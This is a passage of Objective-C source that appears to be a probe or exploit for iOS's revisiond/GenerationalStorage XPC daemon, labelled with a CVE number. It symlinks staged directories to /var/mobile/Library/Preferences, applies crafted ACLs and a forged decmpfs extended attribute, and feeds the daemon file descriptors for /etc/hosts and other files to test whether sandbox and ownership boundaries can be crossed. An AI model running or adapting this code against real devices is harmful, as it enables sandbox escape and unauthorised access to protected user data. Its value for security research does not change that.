                                        ssize_t repRlLen = repSymP ? readlink(repSymP.fileSystemRepresentation, repRl, sizeof(repRl) - 1) : -1;
                                        if (repRlLen >= 0) repRl[repRlLen] = '\0';
                                        int symOpen = repSymP ? open(repSymP.fileSystemRepresentation, O_RDONLY) : -1;
                                        int symOpenErr = (symOpen >= 0) ? 0 : errno;
                                        if (symOpen >= 0) close(symOpen);
                                        [report appendFormat:@"  GS replaceWithStgDirSym: ok=%d err=%@ docLs=%d(m=0%o) curDoc=%@(ls=%d,m=0%o) symLs=%d(m=0%o,rl=%s,open=%d)\n",
                                         (int)repOk, repE ? repE.localizedDescription : @"none",
                                         repLs, (unsigned)repSt.st_mode,
                                         checkRoot.lastPathComponent ?: @"nil", noExtLs, (unsigned)noExtSt.st_mode,
                                         symLs, (unsigned)symSt.st_mode, repRlLen >= 0 ? repRl : "err", symOpenErr];
                                        if (noExtLs == 0 && checkRoot && ![checkRoot isEqualToString:xpcProbePath]) {
                                            [[NSFileManager defaultManager] removeItemAtPath:checkRoot error:nil];
                                        }
                                    }
                                }
                                // CVE-2026-112487 container-owned ACL + symlinked-document + external-dir-symlink staging check
                                [KPLog.shared setBreadcrumb:@"xpc:rev:tmp_acl_sym"];
                                [KPLog.shared append:@"[xpc.daemons] GS tmpAclSymCheck start"];
                                {
                                    NSString *tmpAclDir = [NSTemporaryDirectory() stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_acl_dir_%d", getpid()]];
                                    [[NSFileManager defaultManager] removeItemAtPath:tmpAclDir error:nil];
                                    [[NSFileManager defaultManager] createDirectoryAtPath:tmpAclDir withIntermediateDirectories:YES attributes:nil error:nil];
                                    int tmpAclRc = -1, tmpAclErr = 0;
#if __has_include(<sys/acl.h>)
                                    typedef int (*KPMbrUidFn2)(uid_t, uuid_t);
                                    typedef acl_t (*KPAclInitFn2)(int);
                                    typedef int (*KPAclCreateEntryFn2)(acl_t *, acl_entry_t *);
                                    typedef int (*KPAclSetTagFn2)(acl_entry_t, acl_tag_t);
                                    typedef int (*KPAclSetQualFn2)(acl_entry_t, const void *);
                                    typedef int (*KPAclGetPermsetFn2)(acl_entry_t, acl_permset_t *);
                                    typedef int (*KPAclAddPermFn2)(acl_permset_t, acl_perm_t);
                                    typedef int (*KPAclGetFlagsetFn2)(acl_entry_t, acl_flagset_t *);
                                    typedef int (*KPAclAddFlagFn2)(acl_flagset_t, acl_flag_t);
                                    typedef int (*KPAclSetFileFn2)(const char *, acl_type_t, acl_t);
                                    typedef int (*KPAclFreeFn2)(void *);
                                    KPMbrUidFn2 mbrFn2 = (KPMbrUidFn2)dlsym(RTLD_DEFAULT, "mbr_uid_to_uuid");
                                    KPAclInitFn2 fnInit2 = (KPAclInitFn2)dlsym(RTLD_DEFAULT, "acl_init");
                                    KPAclCreateEntryFn2 fnCe2 = (KPAclCreateEntryFn2)dlsym(RTLD_DEFAULT, "acl_create_entry");
                                    KPAclSetTagFn2 fnTag2 = (KPAclSetTagFn2)dlsym(RTLD_DEFAULT, "acl_set_tag_type");
                                    KPAclSetQualFn2 fnQual2 = (KPAclSetQualFn2)dlsym(RTLD_DEFAULT, "acl_set_qualifier");
                                    KPAclGetPermsetFn2 fnGp2 = (KPAclGetPermsetFn2)dlsym(RTLD_DEFAULT, "acl_get_permset");
                                    KPAclAddPermFn2 fnAp2 = (KPAclAddPermFn2)dlsym(RTLD_DEFAULT, "acl_add_perm");
                                    KPAclGetFlagsetFn2 fnGf2 = (KPAclGetFlagsetFn2)dlsym(RTLD_DEFAULT, "acl_get_flagset_np");
                                    KPAclAddFlagFn2 fnAf2 = (KPAclAddFlagFn2)dlsym(RTLD_DEFAULT, "acl_add_flag_np");
                                    KPAclSetFileFn2 fnSf2 = (KPAclSetFileFn2)dlsym(RTLD_DEFAULT, "acl_set_file");
                                    KPAclFreeFn2 fnFree2 = (KPAclFreeFn2)dlsym(RTLD_DEFAULT, "acl_free");
                                    if (mbrFn2 && fnInit2 && fnCe2 && fnTag2 && fnQual2 && fnGp2 && fnAp2 && fnGf2 && fnAf2 && fnSf2 && fnFree2) {
                                        uuid_t u2 = {0};
                                        if (mbrFn2(getuid(), u2) == 0) {
                                            acl_t a2 = fnInit2(1);
                                            acl_entry_t e2 = NULL;
                                            if (a2 && fnCe2(&a2, &e2) == 0) {
                                                fnTag2(e2, ACL_EXTENDED_ALLOW);
                                                fnQual2(e2, u2);
                                                acl_permset_t ps2 = NULL;
                                                if (fnGp2(e2, &ps2) == 0) {
                                                    fnAp2(ps2, ACL_READ_DATA);
                                                    fnAp2(ps2, ACL_WRITE_DATA);
                                                }
                                                acl_flagset_t fs2 = NULL;
                                                if (fnGf2(e2, &fs2) == 0) {
                                                    fnAf2(fs2, ACL_ENTRY_FILE_INHERIT);
                                                    fnAf2(fs2, ACL_ENTRY_DIRECTORY_INHERIT);
                                                }
                                                errno = 0;
                                                tmpAclRc = fnSf2(tmpAclDir.fileSystemRepresentation, ACL_TYPE_EXTENDED, a2);
                                                tmpAclErr = (tmpAclRc == 0) ? 0 : errno;
                                            }
                                            if (a2) fnFree2(a2);
                                        }
                                    }
#endif
                                    NSString *extDirStg = [tmpAclDir stringByAppendingPathComponent:@"kp5_extdir_stg"];
                                    [[NSFileManager defaultManager] createDirectoryAtPath:extDirStg withIntermediateDirectories:YES attributes:nil error:nil];
                                    NSString *extDirSym = [extDirStg stringByAppendingPathComponent:@"prefs_sym"];
                                    symlink("/var/mobile/Library/Preferences", extDirSym.fileSystemRepresentation);
                                    SEL prepSel2 = NSSelectorFromString(@"prepareAdditionCreationWithItemAtURL:byMoving:creationInfo:error:");
                                    SEL crStgSel2 = NSSelectorFromString(@"createAdditionStagedAtURL:creationInfo:completionHandler:");
                                    int extDirPrepOk = 0, extDirCrOk = 0, extDirOpen = -1, extDirOpenErr = 0;
                                    NSString *extDirUrlStr = @"nil";
                                    if ([xpcStore respondsToSelector:prepSel2] && [xpcStore respondsToSelector:crStgSel2]) {
                                        NSError *prepE2 = nil;
                                        NSDictionary *extInfo = @{
                                            @"kGSAdditionName": [NSString stringWithFormat:@"kp5_extdir_%d", getpid()],
                                            @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                        };
                                        NSURL *stagedExtURL = ((NSURL *(*)(id, SEL, NSURL *, BOOL, NSDictionary *, NSError **))objc_msgSend)(
                                            xpcStore, prepSel2, [NSURL fileURLWithPath:extDirStg], YES, extInfo, &prepE2);
                                        if (stagedExtURL) {
                                            extDirPrepOk = 1;
                                            dispatch_semaphore_t edSem = dispatch_semaphore_create(0);
                                            __block id edAdd = nil;
                                            ((void (*)(id, SEL, NSURL *, NSDictionary *, void (^)(id, NSError *)))objc_msgSend)(
                                                xpcStore, crStgSel2, stagedExtURL, extInfo, ^(id addObj, NSError *ce) {
                                                    (void)ce;
                                                    edAdd = addObj;
                                                    dispatch_semaphore_signal(edSem);
                                                });
                                            dispatch_semaphore_wait(edSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                            if (edAdd) {
                                                extDirCrOk = 1;
                                                NSURL *edUrl = [edAdd respondsToSelector:@selector(url)] ? ((NSURL *(*)(id, SEL))objc_msgSend)(edAdd, @selector(url)) : nil;
                                                extDirUrlStr = edUrl.path ?: @"nil";
                                                if (edUrl.path) {
                                                    NSString *probeSub = [edUrl.path stringByAppendingPathComponent:@"prefs_sym/com.apple.Preferences.plist"];
                                                    errno = 0;
                                                    int fdSub = open(probeSub.fileSystemRepresentation, O_RDONLY);
                                                    extDirOpenErr = (fdSub >= 0) ? 0 : errno;
                                                    extDirOpen = (fdSub >= 0) ? 1 : 0;
                                                    if (fdSub >= 0) close(fdSub);
                                                }
                                            }
                                        }
                                    }
                                    // Symlinked doc path -> permanentStorageForItemAtURL
                                    NSString *symDocReal = [tmpAclDir stringByAppendingPathComponent:@"real_doc.txt"];
                                    NSString *symDocLink = [tmpAclDir stringByAppendingPathComponent:@"sym_doc.txt"];
                                    [@"kp5_real_doc" writeToFile:symDocReal atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                    symlink(symDocReal.fileSystemRepresentation, symDocLink.fileSystemRepresentation);
                                    SEL permMgrSel = NSSelectorFromString(@"permanentStorageForItemAtURL:allocateIfNone:error:");
                                    NSError *symDocErr = nil;
                                    Class symMgrCls = NSClassFromString(@"GSStorageManager");
                                    SEL symMgrSel = NSSelectorFromString(@"manager");
                                    id symMgr = (symMgrCls && [symMgrCls respondsToSelector:symMgrSel]) ?
                                        ((id (*)(id, SEL))objc_msgSend)(symMgrCls, symMgrSel) : nil;
                                    id symDocStore = (symMgr && [symMgr respondsToSelector:permMgrSel]) ?
                                        ((id (*)(id, SEL, NSURL *, BOOL, NSError **))objc_msgSend)(symMgr, permMgrSel, [NSURL fileURLWithPath:symDocLink], YES, &symDocErr) : nil;
                                    [report appendFormat:@"  GS tmpAclSym(112487): tmpAcl=%d(%d) extDir=(prep=%d,cr=%d,open=%d/%d,url=%@) symDoc=(store=%d,err=%@)\n",
                                     tmpAclRc, tmpAclErr, extDirPrepOk, extDirCrOk, extDirOpen, extDirOpenErr,
                                     extDirUrlStr.lastPathComponent ?: @"nil",
                                     symDocStore != nil, symDocErr ? symDocErr.localizedDescription : @"none"];

                                    // 27.0->27.2 GenerationalStorage copy/ownership checks on a live nx remoteID=77 session (fresh document handle)
                                    int copyMoveNoOk = 0, copyTmpSeen = 0, repItemOk = 0;
                                    __block int extFdOk = 0, nonStgFdOk = 0, nxOpen77Ok = 0;
                                    __block NSString *extFdErr = @"none", *nonStgErr = @"none";
                                    SEL crAddSel2 = NSSelectorFromString(@"createAdditionInStorage:stagedFileDescriptor:creationInfo:completionHandler:");
                                    SEL openStorSel2 = NSSelectorFromString(@"permanentStorageOpenForHandle:withRemoteID:andDocumentID:reply:");
                                    SEL closeStSel2 = NSSelectorFromString(@"permanentStorageClose:");
                                    uint64_t nxCopyRemoteId = 77ULL;
                                    NSString *rem77DocPath = [tmpAclDir stringByAppendingPathComponent:[NSString stringWithFormat:@"kp5_rem77_%d.txt", getpid()]];
                                    [@"kp5_rem77_doc" writeToFile:rem77DocPath atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                    id rem77Store = (symMgr && [symMgr respondsToSelector:permMgrSel]) ?
                                        ((id (*)(id, SEL, NSURL *, BOOL, NSError **))objc_msgSend)(symMgr, permMgrSel, [NSURL fileURLWithPath:rem77DocPath], YES, NULL) : nil;
                                    id rem77DocIdObj = nil;
                                    if (rem77Store) {
                                        @try { rem77DocIdObj = [rem77Store valueForKey:@"documentID"]; } @catch (NSException *ex) { (void)ex; }
                                    }
                                    NSFileHandle *rem77Fh = [NSFileHandle fileHandleForReadingAtPath:rem77DocPath];
                                    id nxCopy = nil;
                                    if (gsProto && rem77Fh && rem77DocIdObj && protocol_getMethodDescription(gsProto, openStorSel2, YES, YES).name != NULL) {
                                        typedef id (*KPGSIfaceFn3)(void);
                                        KPGSIfaceFn3 gsIfaceFn3 = (KPGSIfaceFn3)dlsym(RTLD_DEFAULT, "GSDaemonInterface");
                                        id copyIface = gsIfaceFn3 ? gsIfaceFn3() : [ifaceCls interfaceWithProtocol:gsProto];
                                        nxCopy = [(id)[nxCls alloc] initWithMachServiceName:@"com.apple.revisiond" options:0];
                                        [nxCopy setRemoteObjectInterface:copyIface];
                                        [nxCopy setInterruptionHandler:^{}];
                                        [nxCopy setInvalidationHandler:^{}];
                                        [nxCopy resume];
                                        dispatch_semaphore_t o77Sem = dispatch_semaphore_create(0);
                                        id pO77 = [nxCopy remoteObjectProxyWithErrorHandler:^(NSError *err) { (void)err; dispatch_semaphore_signal(o77Sem); }];
                                        void (^o77Blk)(NSNumber *, NSData *, NSData *, NSError *) = ^(NSNumber *num, NSData *d1, NSData *d2, NSError *e) {
                                            (void)d1; (void)d2;
                                            nxOpen77Ok = (num != nil && !e) ? 1 : 0;
                                            dispatch_semaphore_signal(o77Sem);
                                        };
                                        ((void (*)(id, SEL, NSFileHandle *, uint64_t, id, void (^)(NSNumber *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                            pO77, openStorSel2, rem77Fh, nxCopyRemoteId, rem77DocIdObj, o77Blk);
                                        dispatch_semaphore_wait(o77Sem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    }
                                    NSString *mvNoFile = [tmpAclDir stringByAppendingPathComponent:@"kp5_mvno_src.txt"];
                                    [@"kp5_mvno_body" writeToFile:mvNoFile atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                    static const uint8_t dcMv[20] = { 0x66,0x70,0x6d,0x63, 0x03,0x00,0x00,0x00, 0x04,0x00,0x00,0x00,0x00,0x00,0x00,0x00, 0xff,'m','v','n' };
                                    setxattr(mvNoFile.fileSystemRepresentation, "com.apple.decmpfs", dcMv, sizeof(dcMv), 0, 0);
                                    if ([xpcStore respondsToSelector:prepSel2]) {
                                        NSError *mvNoE = nil;
                                        NSDictionary *mvInfo = @{
                                            @"kGSAdditionName": [NSString stringWithFormat:@"kp5_mvno_%d", getpid()],
                                            @"kGSAdditionNameSpace": @"com.apple.documentversions"
                                        };
                                        NSURL *mvNoStg = ((NSURL *(*)(id, SEL, NSURL *, BOOL, NSDictionary *, NSError **))objc_msgSend)(
                                            xpcStore, prepSel2, [NSURL fileURLWithPath:mvNoFile], NO, mvInfo, &mvNoE);
                                        if (mvNoStg) {
                                            copyMoveNoOk = 1;
                                            struct stat mvSt = {0};
                                            if (lstat(mvNoStg.path.fileSystemRepresentation, &mvSt) == 0) copyTmpSeen = 1;
                                            if ([xpcStore respondsToSelector:crStgSel2]) {
                                                dispatch_semaphore_t mSem = dispatch_semaphore_create(0);
                                                ((void (*)(id, SEL, NSURL *, NSDictionary *, void (^)(id, NSError *)))objc_msgSend)(
                                                    xpcStore, crStgSel2, mvNoStg, mvInfo, ^(id a, NSError *ce) { (void)a; (void)ce; dispatch_semaphore_signal(mSem); });
                                                dispatch_semaphore_wait(mSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                            }
                                        }
                                    }
                                    int nonStgFd = open(mvNoFile.fileSystemRepresentation, O_RDONLY);
                                    if (nonStgFd >= 0) {
                                        NSFileHandle *nsFh = [[NSFileHandle alloc] initWithFileDescriptor:nonStgFd closeOnDealloc:YES];
                                        if (nxCopy && nxOpen77Ok) {
                                            dispatch_semaphore_t nSem = dispatch_semaphore_create(0);
                                            id pNs = [nxCopy remoteObjectProxyWithErrorHandler:^(NSError *err) { nonStgErr = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(nSem); }];
                                            NSDictionary *nsInfo = @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_nonstg_%d", getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" };
                                            void (^nsBlk)(NSDictionary *, NSData *, NSData *, NSError *) = ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                (void)cd1; (void)cd2;
                                                nonStgFdOk = (info != nil && !e) ? 1 : 0;
                                                if (e) nonStgErr = e.localizedDescription ?: @"err";
                                                dispatch_semaphore_signal(nSem);
                                            };
                                            ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                pNs, crAddSel2, (int64_t)nxCopyRemoteId, nsFh, nsInfo, nsBlk);
                                            dispatch_semaphore_wait(nSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                        }
                                        [nsFh closeFile];
                                    }
                                    int extHostsFd = open("/etc/hosts", O_RDONLY);
                                    if (extHostsFd >= 0) {
                                        NSFileHandle *ehFh = [[NSFileHandle alloc] initWithFileDescriptor:extHostsFd closeOnDealloc:YES];
                                        if (nxCopy && nxOpen77Ok) {
                                            dispatch_semaphore_t eSem = dispatch_semaphore_create(0);
                                            id pEh = [nxCopy remoteObjectProxyWithErrorHandler:^(NSError *err) { extFdErr = err.localizedDescription ?: @"xpc"; dispatch_semaphore_signal(eSem); }];
                                            NSDictionary *ehInfo = @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_hosts_%d", getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" };
                                            void (^ehBlk)(NSDictionary *, NSData *, NSData *, NSError *) = ^(NSDictionary *info, NSData *cd1, NSData *cd2, NSError *e) {
                                                (void)cd1; (void)cd2;
                                                extFdOk = (info != nil && !e) ? 1 : 0;
                                                if (e) extFdErr = e.localizedDescription ?: @"err";
                                                dispatch_semaphore_signal(eSem);
                                            };
                                            ((void (*)(id, SEL, int64_t, NSFileHandle *, NSDictionary *, void (^)(NSDictionary *, NSData *, NSData *, NSError *)))objc_msgSend)(
                                                pEh, crAddSel2, (int64_t)nxCopyRemoteId, ehFh, ehInfo, ehBlk);
                                            dispatch_semaphore_wait(eSem, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                        }
                                        [ehFh closeFile];
                                    }
                                    if (nxCopy && nxOpen77Ok && protocol_getMethodDescription(gsProto, closeStSel2, YES, YES).name != NULL) {
                                        id pC77 = [nxCopy remoteObjectProxyWithErrorHandler:^(NSError *err) { (void)err; }];
                                        ((void (*)(id, SEL, int64_t))objc_msgSend)(pC77, closeStSel2, (int64_t)nxCopyRemoteId);
                                    }
                                    if (nxCopy) [nxCopy invalidate];
                                    if (rem77Fh) [rem77Fh closeFile];
                                    rem77Store = nil;
                                    unlink(rem77DocPath.fileSystemRepresentation);
                                    SEL repItemSel = NSSelectorFromString(@"replaceDocumentWithContentsOfItemAtURL:preservingCurrentVersionWithCreationInfo:createdAddition:error:");
                                    if ([xpcStore respondsToSelector:repItemSel]) {
                                        NSString *repSrc = [tmpAclDir stringByAppendingPathComponent:@"kp5_rep_src.txt"];
                                        [@"kp5_rep_body" writeToFile:repSrc atomically:YES encoding:NSUTF8StringEncoding error:nil];
                                        id crRepAdd = nil; NSError *repE = nil;
                                        BOOL rok = ((BOOL (*)(id, SEL, NSURL *, NSDictionary *, id __autoreleasing *, NSError **))objc_msgSend)(
                                            xpcStore, repItemSel, [NSURL fileURLWithPath:repSrc],
                                            @{ @"kGSAdditionName": [NSString stringWithFormat:@"kp5_rep_%d", getpid()], @"kGSAdditionNameSpace": @"com.apple.documentversions" },
                                            &crRepAdd, &repE);
                                        repItemOk = rok ? 1 : 0;
                                    }
                                    [report appendFormat:@"  GS tmpCopyBoundary(112487): rem77=%d mvNo=(%d,stg=%d) nonStgFd=(%d,%@) hostsFd=(%d,%@) repItem=%d\n",
                                     nxOpen77Ok, copyMoveNoOk, copyTmpSeen, nonStgFdOk, nonStgErr, extFdOk, extFdErr, repItemOk];
                                    [[NSFileManager defaultManager] removeItemAtPath:tmpAclDir error:nil];
                                }
                                SEL rmNsSel2 = NSSelectorFromString(@"removeAllAdditionsForNamespaces:completionHandler:");
                                if ([xpcStore respondsToSelector:rmNsSel2]) {
                                    dispatch_semaphore_t rmSem2 = dispatch_semaphore_create(0);
                                    __block NSString *rmRes2 = @"WAIT";
                                    ((void (*)(id, SEL, NSArray *, void (^)(NSError *)))objc_msgSend)(
                                        xpcStore, rmNsSel2, @[@"com.apple.documentversions"], ^(NSError *re) {
                                            rmRes2 = re ? re.localizedDescription : @"none";
                                            dispatch_semaphore_signal(rmSem2);
                                        });
                                    dispatch_semaphore_wait(rmSem2, dispatch_time(DISPATCH_TIME_NOW, 800 * NSEC_PER_MSEC));
                                    [report appendFormat:@"  GS cleanup(removeAll): err=%@\n", rmRes2];
                                }
                            }
                        }
                    }
                    [fh closeFile];
                }
                [[NSFileManager defaultManager] removeItemAtPath:xpcProbePath error:nil];
            }
            dispatch_semaphore_wait(nxSem, dispatch_time(DISPATCH_TIME_NOW, 500 * NSEC_PER_MSEC));
            [nx invalidate];
            [report appendFormat:@"  NSXPC revisiond (opt=%lu proto=%s): %@ (lastErr=%@)\n",
             (unsigned long)opt.unsignedIntegerValue, gsProto ? "GSProtocol" : "NSObject", nxStatus, lastErrStr];
        }
    } else {
        [report appendString:@"  NSXPCConnection class unavailable in runtime\n"];
    }

    [report appendString:@"\nVERDICT: XPC_MATRIX_COMPLETE\n"];
    return report;
}

@end
